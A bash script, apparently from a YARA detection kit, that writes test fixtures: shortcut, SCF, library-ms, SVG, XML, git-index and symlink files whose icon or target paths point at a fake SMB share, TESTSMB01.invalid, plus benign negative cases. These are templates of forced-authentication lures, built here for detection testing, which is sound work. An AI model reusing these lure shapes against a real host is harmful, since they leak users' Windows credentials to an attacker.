#!/usr/bin/env bash
# Build synthetic lure files for testing the YARA rules in this kit.
#
# IMPORTANT: every remote path in these fixtures is FAKE and uses a .invalid TLD /
# a non-routable host name (TESTSMB01). Nothing here resolves, and nothing here is
# fetched. These files are never opened by a parser and never handed to a resolver.
# Their only purpose is to give the YARA rules something to match so we can prove
# the rules fire on the class shape rather than on a single CVE.
set -euo pipefail

OUT="${1:-$(dirname "$0")/../test_files}"
mkdir -p "$OUT"
rm -f "$OUT"/*

# ---------------------------------------------------------------- .LNK shell link
python3 - "$OUT/test_remote.lnk" <<'PY'
import struct, sys
path = sys.argv[1]
# Shell link header (20 bytes GUID + flags + attrs) then an IDList whose display
# name is a UNC path. No real host: TESTSMB01.invalid only.
# HeaderSize = 0x0000004C, then LinkCLSID {00021401-0000-0000-C000-000000000046}
guid = struct.pack('<I', 0x0000004C) + bytes.fromhex('01140200000000c00000000000000046')
body = b''
# LinkTargetIDList
unc = b'\\\\TESTSMB01.invalid\\public\\invoice.lnk'
idlist = bytes([len(unc) + 1]) + unc + b'\x00\x00'
body += b'\x00\x01\x00\x14' + struct.pack('<H', len(idlist)) + idlist
# Extra data: an icon file reference pointing at the remote share
icon = 'TESTSMB01.invalid\\icons\\doc.ico'
extra = b'\x00\x00\x00\x00'  # header attributes
extra += struct.pack('<I', 1) + icon.encode('ascii') + b'\x00\x00\x00'  # bytes-safe
with open(path, 'wb') as fh:
    fh.write(guid + body + extra)
print('wrote', path)
PY

# ---------------------------------------------------------------- .URL shortcut
cat > "$OUT/test_remote.url" <<'EOF'
[InternetShortcut]
URL=file://TESTSMB01.invalid/public/report.html
IconFile=\\TESTSMB01.invalid\icons\report.ico
IconIndex=0
EOF

# ---------------------------------------------------------------- .SCF shell command file
cat > "$OUT/test_remote.scf" <<'EOF'
[Shell]
Command=2
IconFile=\\TESTSMB01.invalid\share\folder.ico
TipFrame=0
EOF

# ---------------------------------------------------------------- .library-ms
cat > "$OUT/test_remote.library-ms" <<'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<library version="1" xmlns="http://schemas.microsoft.com/windows">
  <references>
    <reference path="\\TESTSMB01.invalid\documents\" />
  </references>
</library>
EOF

# ---------------------------------------------------------------- SVG with remote asset
cat > "$OUT/test_remote.svg" <<'EOF'
<?xml version="1.0" standalone="no"?>
<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64" version="1.1">
  <image xlink:href="\\TESTSMB01.invalid\assets\logo.png" x="0" y="0" width="64" height="64"/>
  <use href="file://TESTSMB01.invalid/assets/sprite.svg#icon"/>
</svg>
EOF

# ---------------------------------------------------------------- XML remote namespace
cat > "$OUT/test_remote_ns.xml" <<'EOF'
<?xml version="1.0"?>
<project xmlns="http://www.example.org/archi"
         xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
         xsi:schemaLocation="\\TESTSMB01.invalid\schemas\archi.xsd">
  <name>synthetic-fixture-do-not-open</name>
</project>
EOF

# ---------------------------------------------------------------- clean files (must NOT match)
printf 'hello, this is a benign plain text file\n' > "$OUT/benign.txt"
cat > "$OUT/benign_local.lnk" <<'EOF'
[InternetShortcut]
URL=https://example.com/
IconFile=%SystemRoot%\system32\shell32.dll
EOF
python3 -c "
import sys
# Minimal, well-formed but remote-reference-free EMF-ish header for the negative test.
sys.stdout.buffer.write(b' EMF' + b'\x00'*64)
" > "$OUT/benign_metafile.emf"
printf '<?xml version="1.0"?>\n<root xmlns="http://example.org/ns"><a/></root>\n' > "$OUT/benign_ns.xml"

# ---------------------------------------------------------------- git index with a symlink-ish entry
python3 - "$OUT/benign_repo.git" <<'PY'
import sys, struct
# A fake git index header. Mode 120000 (symlink) with a LOCAL relative target.
hdr = b'DIRC' + struct.pack('>II', 0, 2)
entry = struct.pack('>IIII', 0o120000 << 16, 0, 0, 0) + b'local-relative-target\x00'
with open(sys.argv[1], 'wb') as fh:
    fh.write(hdr + entry)
print('wrote', sys.argv[1])
PY
python3 - "$OUT/malicious_repo.git" <<'PY'
import sys, struct
hdr = b'DIRC' + struct.pack('>II', 0, 2)
entry = struct.pack('>IIII', 0o120000 << 16, 0, 0, 0) + b'\\\\TESTSMB01.invalid\\x\\y\x00'
with open(sys.argv[1], 'wb') as fh:
    fh.write(hdr + entry)
print('wrote', sys.argv[1])
PY

# ---------------------------------------------------------------- symlink with remote target
ln -sfn '\\TESTSMB01.invalid\payload\tool' "$OUT/link_to_testshare" 2>/dev/null || true
ln -sfn './benign.txt' "$OUT/link_local_benign" 2>/dev/null || true

ls -la "$OUT"
echo "FIXTURES: $(ls "$OUT" | wc -l) files in $OUT"